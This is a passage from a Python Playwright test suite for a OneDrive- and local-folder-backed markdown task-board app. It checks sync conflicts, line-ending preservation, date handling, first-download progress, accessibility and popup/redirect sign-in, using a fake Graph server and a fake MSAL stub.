    check("never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("device copy (OneDrive): no page errors", not errors, errors[:3])
    ctx.close()

    # local folder: an edit made outside the app while it was closed shows up after a restart
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "local", "todo.pollMs": 86400000}))
    page.goto(APP)
    page.evaluate("""async () => {
        const root = await navigator.storage.getDirectory(); try { await root.removeEntry('dc', { recursive:true }); } catch {}
        const d = await root.getDirectoryHandle('dc', { create:true });
        const put = async (n, s) => { const w = await (await d.getFileHandle(n, { create:true })).createWritable(); await w.write(s); await w.close(); };
        await put('one.md', '---\\nid: t-1\\ntitle: One\\nstatus: open\\norder: 1\\n---\\n');
        await put('two.md', '---\\nid: t-2\\ntitle: Two\\nstatus: open\\norder: 2\\n---\\n');
        await __todo.useStore(new __todo.FsStore(d));
        const db = await new Promise(r => { const q = indexedDB.open('task-board', 1); q.onupgradeneeded = () => q.result.createObjectStore('kv'); q.onsuccess = () => r(q.result); });
        await new Promise(r => { const tx = db.transaction('kv', 'readwrite'); tx.objectStore('kv').put(d, 'dir'); tx.oncomplete = r; }); }""")
    page.wait_for_selector(".row")
    check("local folder runs on the device-copy layer", page.evaluate("__todo.S.store.cachedLayer === true && __todo.S.store.kind === 'local'"))
    page.evaluate("""async () => { const d = await (await navigator.storage.getDirectory()).getDirectoryHandle('dc');
        await new Promise(r => setTimeout(r, 20));
        const w = await (await d.getFileHandle('two.md')).createWritable(); await w.write('---\\nid: t-2\\ntitle: Two (edited outside)\\nstatus: open\\norder: 2\\n---\\n'); await w.close(); }""")
    page.reload(); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true")
    info = page.evaluate("__todo.S.store.info()")
    check("local folder: the outside edit shows after a restart", page.evaluate("__todo.all().some(t => t.title === 'Two (edited outside)')"))
    check("…started from the copy and re-read only the changed file", info["fromCopyAtStart"] == 2 and info["downloaded"] == 1, info)
    check("device copy (local): no page errors", not errors, errors[:3])
    ctx.close()


def test_agent_round1(browser):
    print("\n[19] Agent round 1 fixes (T1-1 … T1-11)")
    od_init = lambda **kv: TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.everSignedIn": True, **kv})
    ready = "__todo.S.store && __todo.S.store.ready === true"
    tid = lambda page, f: page.evaluate("f => __todo.all().find(t => t.file === f || t.file.endsWith('/' + f)).id", f)

    def hold_delta(page):                       # hold the device copy's change-feed check (the start-up window)
        held = []
        def h(route, req):
            if "/delta" in req.url and "token=" in req.url: held.append((route, req))
            else: route.fallback()
        page.route("https://graph.microsoft.com/**", h)
        return held, h

    def release(fg, page, held, h):
        page.unroute("https://graph.microsoft.com/**", h)
        for r, req in held: fg._handle(r, req)
        page.wait_for_function(ready, timeout=5000); page.wait_for_timeout(300)

    # --- T1-1: editing during the device-copy start-up window never silently drops another device's edit
    for case in ("typed in the window", "opened in the window"):
        fg = FakeGraph(FOLDER, dict(TEST_FILES))
        ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Test List"}))
        fg.install(page)
        page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
        fg.ext_edit("sub-2.md", fg.files()["sub-2.md"].replace("yyy", "yyy\n\nADDED-ELSEWHERE"))
        held, h = hold_delta(page)
        page.reload(); page.wait_for_selector(".row"); page.wait_for_timeout(300)
        in_window = page.evaluate("__todo.S.store.ready === false") and len(held) >= 1
        page.evaluate("id => __todo.openDrawer(id)", tid(page, "sub-2.md")); page.wait_for_selector("#drawer.open")
        if case == "typed in the window":
            page.evaluate("() => __todo.S.editor.setMarkdown('yyy\\n\\nTYPED-HERE')")
            release(fg, page, held, h)
            check(f"T1-1 ({case}): cached rows shown while the check is pending", in_window)
            check(f"T1-1 ({case}): the 'changed elsewhere' banner shows", page.locator("#d-banner.on").count() == 1)
            page.click("#d-save"); page.wait_for_timeout(500)
            check(f"T1-1 ({case}): Save → conflict dialog, the other edit is still on disk",
                  "Changed elsewhere" in page.inner_text("#modal") and "ADDED-ELSEWHERE" in fg.files()["sub-2.md"], fg.files()["sub-2.md"])
            page.click("#modal [data-a=both]"); page.wait_for_timeout(600)
            names = [n for n in fg.files() if n.split("/")[-1].startswith("sub-2 (conflict")]
            check(f"T1-1 ({case}): Keep both → both versions are kept", names and "TYPED-HERE" in fg.files()[names[0]] and "ADDED-ELSEWHERE" in fg.files()["sub-2.md"], list(fg.files()))
        else:
            release(fg, page, held, h)
            check(f"T1-1 ({case}): the untouched editor is refilled with the fresh text", "ADDED-ELSEWHERE" in page.evaluate("__todo.S.editor.getMarkdown()"))
            page.evaluate("() => __todo.S.editor.setMarkdown(__todo.S.editor.getMarkdown() + '\\n\\nTYPED-AFTER')")
            page.click("#d-save"); page.wait_for_timeout(500)
            f = fg.files()["sub-2.md"]
            check(f"T1-1 ({case}): the save keeps both edits", "ADDED-ELSEWHERE" in f and "TYPED-AFTER" in f, f)
        check(f"T1-1 ({case}): never wrote without If-Match", not fg.violations, fg.violations[:3])
        check(f"T1-1 ({case}): no page errors", not errors, errors[:3])
        ctx.close()

    # --- T1-2, T1-4, T1-5 on a fake OneDrive with tricky files
    fm = lambda i, title, extra="": f"---\nid: {i}\ntitle: {title}\nstatus: open\nlist: Inbox\norder: 1\n{extra}---\n"
    files = {
        "dash.md": fm("t-a", "Dash") + "\n- [ ] Rain jacket\n- [x] Charger\nsee file_name and C:\\dev\\path\n  indented line \n\n| a | b |\n|---|---|\n| 1 | 2 |\n",
        "no-blank.md": fm("t-b", "No blank") + "Text added\nxxx",
        "crlf.md": (fm("t-c", "Crlf trip") + "\n- [x] Charger\n- [ ] Passport\n").replace("\n", "\r\n"),
        "bad-due.md": fm("t-d", "Bad due", "due: 10/20/2026\nrepeat: daily\n"),
        "bad-due-2.md": fm("t-e", "Bad due two", "due: tomorrow\n") + "\nnotes\n",
        "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox"]\n}\n',
    }
    fg = FakeGraph(FOLDER, dict(files))
    ctx, page, errors = new_page(browser, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    for name in ("dash.md", "no-blank.md"):
        page.evaluate("id => __todo.openDrawer(id)", tid(page, name)); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(150)
        page.fill("#f-title", page.input_value("#f-title") + " X"); page.click("#d-saveclose"); page.wait_for_timeout(400)
        orig, new = files[name], fg.files()[name]
        body = lambda s: s.split("\n---\n", 1)[1]
        check(f"T1-2: changing only the title of {name} leaves the body byte for byte (Formatted editor)", body(new) == body(orig) and "X\n" in new, repr(new))
    page.evaluate("id => __todo.openDrawer(id)", tid(page, "dash.md")); page.wait_for_selector("#drawer.open")
    page.evaluate("() => __todo.S.editor.setMarkdown(__todo.S.editor.getMarkdown() + '\\n\\nNEW LINE')")
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    check("T1-2: an edited body is still saved", "NEW LINE" in fg.files()["dash.md"])
    # T1-5: CRLF
    check("T1-5: a CRLF file's checklist counts", page.evaluate("__todo.checklistBlocks(__todo.get('t-c').body).length") == 2)
    page.locator(".row[data-id=t-c] [data-act=toggle]").click(); page.wait_for_timeout(300)
    check("T1-5: checking off a CRLF task with an open line asks Check all / only this", "Check all" in page.inner_text("#modal"))
    page.click("#modal [data-a=one]"); page.wait_for_timeout(400)
    f = fg.files()["crlf.md"]
    check("T1-5: …and the file keeps CRLF line endings", "status: done" in f and f.count("\r\n") == f.count("\n"), repr(f))
    # T1-4: unreadable due
    check("T1-4: an unreadable due is flagged ⚠", page.locator(".row[data-id=t-d] .wflag").count() == 1 and "due: 10/20/2026" in page.evaluate("__todo.get('t-d').unknown.join()"))
    page.locator(".row[data-id=t-d] [data-act=toggle]").click(); page.wait_for_timeout(400)
    f = fg.files()["bad-due.md"]
    check("T1-4: a recurring task with an unreadable due checks off normally (no NaN, due kept)", "NaN" not in f and "due: 10/20/2026" in f and "status: done" in f and "repeat: daily" in f, f)
    page.evaluate("id => __todo.openDrawer(id)", "t-e"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(100)
    page.fill("#f-title", "Bad due two X"); page.click("#d-saveclose"); page.wait_for_timeout(400)
    f = fg.files()["bad-due-2.md"]
    check("T1-4: saving another field keeps the unreadable due untouched", "due: tomorrow" in f and "title: Bad due two X" in f, f)
    check("T1-4: nextDue never returns an invalid date", page.evaluate("__todo.nextDue(__todo.parseRepeat('daily'), '10/20/2026', '2026-10-23')") == "2026-10-24")
    check("T1-2/4/5: never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("T1-2/4/5: no page errors", not errors, errors[:3])

    # --- T1-8: Sign out removes this account's device copy
    count = """async () => { const db = await new Promise(r => { const q = indexedDB.open('hta-device-copy'); q.onsuccess = () => r(q.result); });
        return await new Promise(r => { const q = db.transaction('files').objectStore('files').count(); q.onsuccess = () => r(q.result); }); }"""
    n0 = page.evaluate(count)
    page.click("#app-menu"); page.locator("#pop button", has_text="Sign out").click(); page.wait_for_timeout(400)
    n1 = page.evaluate(count)
    check("T1-8: Sign out removes this account's files from the device copy", n0 >= len(files) and n1 == 0, (n0, n1))
    ctx.close()

    # --- T1-3: two local folders with the same name each get their own device copy
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "local", "todo.pollMs": 86400000}) + "window.__TEST_NO_BOOT__ = true;")
    page.goto(APP)
    page.evaluate("""async () => {
        const root = await navigator.storage.getDirectory();
        const mk = async (path, name, title) => { let d = root; for (const p of path.split('/')) d = await d.getDirectoryHandle(p, { create:true });
          const w = await (await d.getFileHandle(name, { create:true })).createWritable();
          await w.write(`---\\nid: ${name}\\ntitle: ${title}\\nstatus: open\\norder: 1\\n---\\n`); await w.close(); return d; };
        for (const r of ['r1a', 'r1b']) try { await root.removeEntry(r, { recursive:true }); } catch {}
        window.__A = await mk('r1a/data', 'a.md', 'Folder A task'); window.__B = await mk('r1b/data', 'b.md', 'Folder B task'); }""")
    open_dir = """async (k) => { window.__seen = []; const mo = new MutationObserver(() => { const ts = [...document.querySelectorAll('#rows .ttl')].map(e => e.textContent); if (ts.length) window.__seen.push(ts.join('|')); });
        mo.observe(document.querySelector('#rows'), { childList:true, subtree:true });
        await __todo.useStore(new __todo.FsStore(window[k])); mo.disconnect(); return { seen: window.__seen, scope: __todo.S.store.scope }; }"""
    a1 = page.evaluate(open_dir, "__A"); b1 = page.evaluate(open_dir, "__B"); a2 = page.evaluate(open_dir, "__A")
    check("T1-3: opening another folder named 'data' never shows the first folder's tasks", not any("Folder A" in s for s in b1["seen"]), b1)
    check("T1-3: each folder has its own copy, found again on reopen", a1["scope"] != b1["scope"] and a1["scope"] == a2["scope"] and a2["seen"][0] == "Folder A task", (a1, b1, a2))
    check("T1-3: no page errors", not errors, errors[:3])
    ctx.close()

    # --- T1-7, T1-10, T1-11 on demo data (phone)
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.view2": "due", "todo.pollMs": 5000}))
    page.clock.install(time=datetime.datetime(2026, 10, 23, 23, 59, 30))
    page.goto(APP); page.wait_for_selector("#tday-today")
    over0 = page.inner_text("[data-tday=over]")
    page.clock.run_for(5 * 60 * 1000); page.wait_for_timeout(200)
    over1 = page.inner_text("[data-tday=over]")
    check("T1-7: after midnight the Today view rolls over without a refresh", over0.endswith("1") and over1.endswith("2"), (over0, over1))
    heads = page.evaluate("[...document.querySelectorAll('.tday-head')].map(e => e.getBoundingClientRect().height)")
    z = page.evaluate("parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--z'))")
    check("T1-10: Today view section headers are ≥ 44 px tall", heads and min(heads) >= 44 * z - 0.5, (heads, z))
    hit = page.evaluate("""() => { const d = document.querySelector('.row .row-date').getBoundingClientRect(), m = document.querySelector('.row .row-more').getBoundingClientRect(); return [d.height, d.width, m.height]; }""")
    check("T1-10 / R2-29: the Today view's date is a ≥ 32 × 34 px target (× text size) and ⋮ is the row's full height (≥ 44 px)", hit[0] >= 32 * z - 0.5 and hit[1] >= 34 * z - 0.5 and hit[2] >= 44 * z - 0.5, (hit, z))
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Home'; __todo.render(); }")
    ttl = page.locator(".row .ttl").first
    check("T1-11: task titles are focusable buttons", ttl.get_attribute("tabindex") == "0" and ttl.get_attribute("role") == "button")
    sl0 = page.evaluate("document.querySelector('#scroller').scrollLeft")
    ttl.focus(); page.keyboard.press("Enter"); page.wait_for_selector("#drawer.open")
    check("T1-11: Enter on a focused title opens the task", page.locator("#drawer.open").count() == 1 and page.evaluate("document.querySelector('#scroller').scrollLeft") == sl0)
    page.click("#d-close"); page.wait_for_timeout(200)
    page.focus("#app-menu"); page.click("#app-menu"); page.locator("#pop button", has_text="Search").click(); page.wait_for_timeout(100)
    page.keyboard.press("Escape"); page.wait_for_timeout(100)
    page.focus("#list-name"); page.evaluate("() => document.querySelector('#list-name').click()"); page.wait_for_timeout(200)
    role = page.evaluate("[document.querySelector('#modal').getAttribute('role'), document.querySelector('#modal').getAttribute('aria-modal'), document.querySelector('#modal').contains(document.activeElement)]")
    check("T1-11: dialogs are role=dialog, aria-modal, and take focus", role == ["dialog", "true", True], role)
    page.keyboard.press("Escape"); page.wait_for_timeout(100)
    check("T1-11: closing a dialog returns focus to what opened it", page.evaluate("document.activeElement && document.activeElement.id") == "list-name")
    check("T1-7/10/11: no page errors", not errors, errors[:3])
    ctx.close()


def test_agent_round2(browser):
    print("\n[20] Agent round 2 fixes (T2-1 … T2-5)")
    od_init = lambda **kv: TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.everSignedIn": True, **kv})
    ready = "__todo.S.store && __todo.S.store.ready === true"
    fm = lambda i, title, extra="": f"---\nid: {i}\ntitle: {title}\nstatus: open\nlist: Inbox\norder: 1\n{extra}---\n"
    today = datetime.date.today().isoformat()
    files = {
        "check-all.md": fm("t-ca", "Check all here") + "\n- [ ] open line\n- [x] done line\n",
        "recycle.md": fm("t-rc", "Recycle here", f"due: {today}\nrepeat: daily\n") + "\n- [x] step one\n",
        "bad-due.md": fm("t-bd", "Bad due", "due: 10/20/2026\n") + "\nnotes\n",
        "goes-away.md": fm("t-ga", "Goes away") + "\nkeep me\n",
        "target.md": "---\nid: t-tg\ntitle: Target\nstatus: open\nlist: Home\norder: 1\n---\n\n- [ ] existing\n",
        "child.md": "---\nid: t-ch\ntitle: Child\nstatus: open\nlist: Inbox\norder: 2\n---\n\nchild notes\n",
        "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox", "Home"]\n}\n',
    }
    fg = FakeGraph(FOLDER, dict(files))
    ctx, page, errors = new_page(browser, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    md = lambda: page.evaluate("__todo.S.editor.getMarkdown()")
    add_text = lambda s: page.evaluate("s => __todo.S.editor.setMarkdown(__todo.S.editor.getMarkdown() + '\\n\\n' + s)", s)

    # T2-1: Check all from the row while the task is open in the drawer
    page.evaluate("() => __todo.openDrawer('t-ca')"); page.wait_for_selector("#drawer.open")
    page.locator(".row[data-id=t-ca] [data-act=toggle]").click(); page.wait_for_selector("#modal [data-a=all]")
    check_all(page); page.wait_for_timeout(500)
    check("T2-1: after Check all, the open drawer shows the checked notes", "[ ]" not in md() and page.input_value("#f-status") == "done", md())
    add_text("EXTRA WORD"); page.click("#d-save"); page.wait_for_timeout(400)
    f = fg.files()["check-all.md"]
    check("T2-1: …and a later notes edit keeps the Check all", "[ ]" not in f and "status: done" in f and "EXTRA WORD" in f, f)
    # T2-1: Recycle from the row while open
    page.evaluate("() => __todo.openDrawer('t-rc')"); page.wait_for_selector("#drawer.open")
    page.locator(".row[data-id=t-rc] [data-act=toggle]").click(); page.wait_for_timeout(500)
    check("T2-1: after Recycle, the open drawer shows the reset notes and the new date", "[ ] step one" in md() and page.input_value("#f-due") > today, (md(), page.input_value("#f-due")))
    add_text("RECYCLE NOTE"); before = fg.files()["recycle.md"]
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("T2-1: Undo waits while the open editor has unsaved edits", fg.files()["recycle.md"] == before and "Save or close" in page.inner_text("#toast"))
    page.click("#d-save"); page.wait_for_timeout(400)
    f = fg.files()["recycle.md"]
    check("T2-1: …and saving the notes keeps the Recycle (unchecked, next date)", "[ ] step one" in f and "[x] step one" not in f and "RECYCLE NOTE" in f and f"due: {today}" not in f, f)
    page.click("#d-close"); page.wait_for_timeout(200)

    # T2-2: clearing the Due field removes an unreadable due
    page.evaluate("() => __todo.openDrawer('t-bd')"); page.wait_for_selector("#drawer.open")
    page.fill("#f-due", "2026-11-01"); page.fill("#f-due", ""); page.fill("#f-title", "Bad due X")
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    f = fg.files()["bad-due.md"]
    check("T2-2: clearing the Due field removes an unreadable due", "due:" not in f and "title: Bad due X" in f, f)

    # T2-3: Keep both after the original was deleted elsewhere → the drawer doesn't carry on as the copy
    page.evaluate("() => __todo.openDrawer('t-ga')"); page.wait_for_selector("#drawer.open")
    add_text("MY EDIT"); fg.ext_delete("goes-away.md")
    page.click("#d-save"); page.wait_for_selector("#modal [data-a=both]"); page.click("#modal [data-a=both]"); page.wait_for_timeout(700)
    copies = [n for n in fg.files() if n.split("/")[-1].startswith("goes-away (conflict")]
    check("T2-3: Keep both on a deleted file saves my version as a copy", copies and "MY EDIT" in fg.files()[copies[0]], list(fg.files()))
    check("T2-3: …and closes the editor instead of silently editing the copy", page.locator("#drawer.open").count() == 0 and "saved as" in page.inner_text("#toast"), page.inner_text("#toast"))

    # T2-5 / R2-5: a demoted, archived task moves into the target's folder
    page.evaluate("async () => { await __todo.doDemote(__todo.get('t-ch'), __todo.get('t-tg'), { keep:true, kids:'move' }); }"); page.wait_for_timeout(400)
    f = fg.files()["child.md"]
    check("T2-5: demote (keep) moves the archived task into the target's folder (no list: line)", "status: archived" in f and "parent: t-tg" in f and "\nlist:" not in f
          and "Home/child.md" in dict(fg.files()), (list(dict(fg.files())), f))
    check("T2-*: never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("T2-*: no page errors", not errors, errors[:3])
    ctx.close()

    # T2-4: first fill on a new device shows progress while every file downloads
    many = {f"task-{i:03}.md": fm(f"t-{i:03}", f"Task {i}") for i in range(30)}
    many["_todo.json"] = '{"format": 3, "lists": ["Inbox"]}\n'
    fg = FakeGraph(FOLDER, many)
    ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    held, seen = [], [0]
    def hold(route, req):
        seen[0] += 1
        if seen[0] > 5: held.append((route, req))
        else: fg._download(route, req)
    page.route("https://fake-dl.test/**", hold)
    page.goto(APP); page.wait_for_selector("#first-fill", timeout=10000); page.wait_for_timeout(300)
    txt = page.inner_text("#first-fill")
    check("T2-4: a new device shows 'Downloading your tasks… n / total' instead of an empty list", "Downloading your tasks" in txt and f"/ {len(many)}" in txt, txt)
    page.unroute("https://fake-dl.test/**", hold)
    for r, req in held: fg._download(r, req)
    page.wait_for_function(ready); page.wait_for_selector(".row")
    check("T2-4: …then the tasks appear", page.locator("#first-fill").count() == 0 and page.locator(".row").count() == 30)
    check("T2-4: no page errors", not errors, errors[:3])
    ctx.close()


def test_agent_round3(browser):
    print("\n[21] Agent round 3 fixes (T3-1, T3-2)")
    od_init = lambda **kv: TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.everSignedIn": True, **kv})
    ready = "__todo.S.store && __todo.S.store.ready === true"
    fm = lambda i, title: f"---\nid: {i}\ntitle: {title}\nstatus: open\nlist: Inbox\norder: 1\n---\n"

    # T3-1: typing while the Check-all save is in flight → banner, and Save asks instead of overwriting
    files = {"ck.md": fm("t-ck", "Check in flight") + "\n- [ ] open line\n- [x] done line\n", "_todo.json": '{"format": 3, "lists": ["Inbox"]}\n'}
    fg = FakeGraph(FOLDER, dict(files))
    ctx, page, errors = new_page(browser, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    held = []
    def hold_put(route, req):
        if req.method == "PUT": held.append((route, req))
        else: route.fallback()
    page.route("https://graph.microsoft.com/**", hold_put)
    page.evaluate("() => __todo.openDrawer('t-ck')"); page.wait_for_selector("#drawer.open")
    page.locator(".row[data-id=t-ck] [data-act=toggle]").click(); page.wait_for_selector("#modal [data-a=all]")
    check_all(page); page.wait_for_timeout(300)
    page.evaluate("() => __todo.S.editor.setMarkdown(__todo.S.editor.getMarkdown() + ' TYPED DURING SAVE')")
    page.unroute("https://graph.microsoft.com/**", hold_put)
    for r, req in held: fg._handle(r, req)
    page.wait_for_timeout(500)
    check("T3-1: typing during the check-off save → the banner shows", page.locator("#d-banner.on").count() == 1)
    page.click("#d-save"); page.wait_for_timeout(400)
    asked = "Changed elsewhere" in page.inner_text("#modal")
    f = fg.files()["ck.md"]
    check("T3-1: …and Save asks first (no silent overwrite of the checkmarks)", asked and "[ ] open line" not in f and "status: done" in f, (asked, f))
    page.click("#modal [data-a=both]"); page.wait_for_timeout(600)
    copies = [n for n in fg.files() if n.split("/")[-1].startswith("ck (conflict")]
    check("T3-1: Keep both keeps the checkmarks and the typed text", copies and "TYPED DURING SAVE" in fg.files()[copies[0]] and "[ ] open line" not in fg.files()["ck.md"], list(fg.files()))
    check("T3-1: never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("T3-1: no page errors", not errors, errors[:3])
    ctx.close()

    # T3-2: during the first download the half-loaded list can't be acted on
    many = {f"task-{i:03}.md": fm(f"t-{i:03}", f"Task {i}") for i in range(20)}
    many["_todo.json"] = '{"format": 3, "lists": ["Inbox"]}\n'
    fg = FakeGraph(FOLDER, many)
    ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    held, seen = [], [0]
    def hold(route, req):
        seen[0] += 1
        if seen[0] > 3: held.append((route, req))
        else: fg._download(route, req)
    page.route("https://fake-dl.test/**", hold)
    page.goto(APP); page.wait_for_selector("#first-fill", timeout=10000); page.wait_for_timeout(300)
    page.click("#app-menu"); page.locator("#pop button", has_text="Show done").click(); page.wait_for_timeout(200)
    check("T3-2: a menu action during the first download keeps the progress line", page.locator("#first-fill").count() == 1 and "No " not in page.inner_text("#rows"), page.inner_text("#rows"))
    check("T3-2: …quick-add stays off", page.evaluate("document.querySelector('#qa').disabled") is True)
    page.click("#list-name"); page.wait_for_timeout(200)
    check("T3-2: …and the list picker waits", page.locator("#modal-bg.on").count() == 0 and "downloading" in page.inner_text("#toast").lower(), page.inner_text("#toast"))
    page.unroute("https://fake-dl.test/**", hold)
    for r, req in held: fg._download(r, req)
    page.wait_for_function(ready); page.wait_for_selector(".row")
    check("T3-2: after the download, the list and quick-add work", page.locator("#first-fill").count() == 0 and page.locator(".row").count() == 20 and page.evaluate("document.querySelector('#qa').disabled") is False)
    page.click("#app-menu"); page.locator("#pop button", has_text="Show done").click()
    check("T3-2: no page errors", not errors, errors[:3])
    ctx.close()


def test_r26_signin_editor(browser):
    print("\n[19] R2-6: sign-in without leaving the app window; editor fits a phone; bigger notes")
    # a fake MSAL with the new steps; each case sets how silent/popup behave
    def auth(account=False, silent="fail", popup="ok", redirect_return=False):
        return ("window.__TEST_AUTH__ = { account: " + ("{ username:'test@example.com' }" if account else "null") +
                ", redirectReturn: " + ("true" if redirect_return else "false") + """,
          async init(){ return { account: this.account, redirectReturn: this.redirectReturn }; },
          async token(){ if (!this.account) throw new __todo.AuthError('no'); return 'fake-token'; },
          async silent(){ window.__silentCalls = (window.__silentCalls||0) + 1; if (SILENT === 'ok'){ this.account = { username:'test@example.com' }; return this.account; }
            throw Object.assign(new Error('x'), { errorCode:'login_required' }); },
          async signInPopup(){ window.__popupCalls = (window.__popupCalls||0) + 1; const how = POPUP;
            if (how === 'ok'){ this.account = { username:'test@example.com' }; return this.account; }
            throw Object.assign(new Error(how), { errorCode: how }); },
          signIn(){ window.__signInCalls = (window.__signInCalls||0) + 1; },
          signOut(){}, user(){ return this.account ? 'test@example.com' : ''; } };""").replace("SILENT", json.dumps(silent)).replace("POPUP", json.dumps(popup))
    base = {"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.list": "Feedback", "todo.everSignedIn": True,
            "todo.lastUser": "test@example.com"}
    calls = lambda page: page.evaluate("({ silent: window.__silentCalls||0, popup: window.__popupCalls||0, redirect: window.__signInCalls||0 })")
    log = lambda page: page.evaluate("localStorage.getItem('todo.deviceLog') || ''")

    # 1. the sign-in was dropped overnight, but Microsoft renews it in the background → no screen at all
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=auth(silent="ok") + ls_init(**base)); fg.install(page)
    page.goto(APP); page.wait_for_selector(".row")
    c = calls(page)
    check("background renewal works → tasks load, no popup, no redirect", c == {"silent": 1, "popup": 0, "redirect": 0}, c)
    check("…logged in Diagnostics", "background renewal ok" in log(page))
    ctx.close()

    # 2. background renewal fails → 'expired' + Sign in; a tap opens the popup; the app window never leaves
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=auth(silent="fail", popup="ok") + ls_init(**base)); fg.install(page)
    page.goto(APP); page.wait_for_selector(".start")
    check("renewal failed: no automatic redirect, 'expired' + Sign in", calls(page)["redirect"] == 0 and "expired" in page.inner_text("#rows"), page.inner_text("#rows")[:100])
    page.click("button:has-text('Sign in with Microsoft')"); page.wait_for_selector(".row")
    c = calls(page)
    check("tap Sign in → popup → tasks load, no redirect", c["popup"] == 1 and c["redirect"] == 0, c)
    check("…logged: renewal failed, popup ok", "background renewal failed" in log(page) and "popup ok" in log(page), log(page)[-300:])
    check("…no stale draft left behind by the popup sign-in", page.evaluate("localStorage.getItem('todo.draft')") is None)
    check("sign-in (popup): no page errors", not errors, errors[:3])
    ctx.close()

    # 3. popups blocked or can't report back → the redirect, in the same tap
    for how in ["popup_window_error", "redirect_bridge_timeout"]:
        ctx, page, errors = new_page(browser, phone=True, init=auth(popup=how) + ls_init(**base))
        page.goto(APP); page.wait_for_selector(".start")
        page.click("button:has-text('Sign in with Microsoft')"); page.wait_for_timeout(300)
        c = calls(page)
        check(f"popup fails ({how}) → falls back to the redirect in the same tap", c["popup"] == 1 and c["redirect"] == 1, c)
        ctx.close()

    # 4. you close the popup → no redirect yet; the next tap uses the redirect (a phone where popups misbehave isn't stuck)
    ctx, page, errors = new_page(browser, phone=True, init=auth(popup="user_cancelled") + ls_init(**base))
    page.goto(APP); page.wait_for_selector(".start")
    page.click("button:has-text('Sign in with Microsoft')"); page.wait_for_timeout(300)
    c = calls(page)
    check("popup closed by you → no redirect, a hint to retry", c["popup"] == 1 and c["redirect"] == 0 and "Sign in again" in page.inner_text("#toast"), (c, page.inner_text("#toast")))
    page.click("button:has-text('Sign in with Microsoft')"); page.wait_for_timeout(300)
    c = calls(page)
    check("…the next tap goes straight to the redirect", c["popup"] == 1 and c["redirect"] == 1, c)
    ctx.close()

    # 5. sign-in expires while a task is open with unsaved edits → popup sign-in keeps everything on screen
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=auth(account=True, popup="ok") + ls_init(**base)); fg.install(page)
    page.goto(APP); page.wait_for_selector(".row")
    page.locator(".row .ttl", has_text="Board View").first.click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    page.fill("#f-title", "Unsaved while signed out")
    page.evaluate("() => { const a = window.__TEST_AUTH__; a._tok = a.token; a.token = async () => { throw new __todo.AuthError('expired'); }; return __todo.poll(true); }")
    page.wait_for_timeout(300)
    check("expired mid-session: no redirect, editor untouched", calls(page)["redirect"] == 0 and page.input_value("#f-title") == "Unsaved while signed out")
    check("…the editor shows 'sign-in expired' with its own Sign in button (the status icon is hidden behind it)", page.locator("#d-auth").is_visible())
    page.evaluate("() => { const a = window.__TEST_AUTH__; a.token = a._tok; }")
    page.click("#d-signin"); page.wait_for_timeout(500)
    c = calls(page)
    check("…tap it → popup → signed in again, the unsaved edit still open, the bar gone", not page.locator("#d-auth").is_visible() and c["popup"] == 1 and c["redirect"] == 0
          and page.evaluate("__todo.S.signedOut") is False and page.input_value("#f-title") == "Unsaved while signed out", c)
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    check("…and it saves normally", "title: Unsaved while signed out" in fg.files()["board-view.md"])
    check("expired mid-session: no page errors", not errors, errors[:3])
    ctx.close()

    # 6. the theory check: a return from a redirect sign-in is logged with the phone/PC decision
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=auth(account=True, redirect_return=True) + ls_init(**base)); fg.install(page)
    page.goto(APP); page.wait_for_selector(".row")
    check("a return from the redirect sign-in is logged, with the layout decision", "back from Microsoft (redirect): PHONE" in log(page), log(page)[-200:])
    page.click("#app-menu"); page.locator("#pop button", has_text="Settings").click(); page.click("#modal [data-a=diag]")
    check("…and shows in Diagnostics", "back from Microsoft (redirect)" in page.input_value("#diag-text"))
    ctx.close()

    # 7. the sign-in bridge: a popup/background answer is handed to the app window, and nothing else starts
    import base64
    def state(kind):
        return base64.urlsafe_b64encode(json.dumps({"id": "bridge-test-1", "meta": {"interactionType": kind}}).encode()).decode().rstrip("=")
    ctx = browser.new_context(viewport={"width": 412, "height": 860})
    main = ctx.new_page(); main.goto(APP + "?nothing")
